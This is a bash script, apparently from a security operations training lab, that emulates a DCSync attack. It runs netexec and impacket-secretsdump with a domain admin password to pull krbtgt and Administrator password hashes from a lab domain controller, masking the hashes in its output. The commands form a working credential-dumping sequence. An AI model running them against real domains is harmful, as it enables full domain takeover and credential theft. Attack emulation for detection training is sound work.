#!/bin/bash
# Phase 4 step 7 — DCSync with a Domain Admin account (T1003.006 OS Credential Dumping: DCSync)
# The attacker pretends to be a domain controller and asks DC01 to replicate password hashes
# (DRSUAPI GetNCChanges). No code runs on DC01 and nothing touches LSASS.
# ASSUMED BREACH: guessing it.helpdesk failed (20k words, step 6), so its password is placed
# in /home/kali/.da-assumed by the operator, as if stolen by phishing.
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/07-dcsync.sh
set -u
cd /home/kali
P=$(cat .da-assumed)
echo "== start $(date -u +%FT%TZ)"
echo "== confirm admin rights on DC01 (netexec shows Pwn3d! for local admin)"
netexec smb 10.10.10.10 -u it.helpdesk -p "$P" </dev/null 2>/dev/null | grep -F '[+]' | sed -E 's/:[^ ]+/:******/'
echo "== DCSync: krbtgt and Administrator hashes (hashes masked in this output)"
impacket-secretsdump "soclab.internal/it.helpdesk:$P@10.10.10.10" -just-dc-user krbtgt -just-dc-ntlm </dev/null 2>&1 \
  | grep -E "krbtgt|DRSUAPI" | sed -E 's/([0-9a-f]{4})[0-9a-f]{28}/\1…/g'
impacket-secretsdump "soclab.internal/it.helpdesk:$P@10.10.10.10" -just-dc-user Administrator -just-dc-ntlm </dev/null 2>&1 \
  | grep -E "^Administrator" | sed -E 's/([0-9a-f]{4})[0-9a-f]{28}/\1…/g'
echo "== end $(date -u +%FT%TZ)"
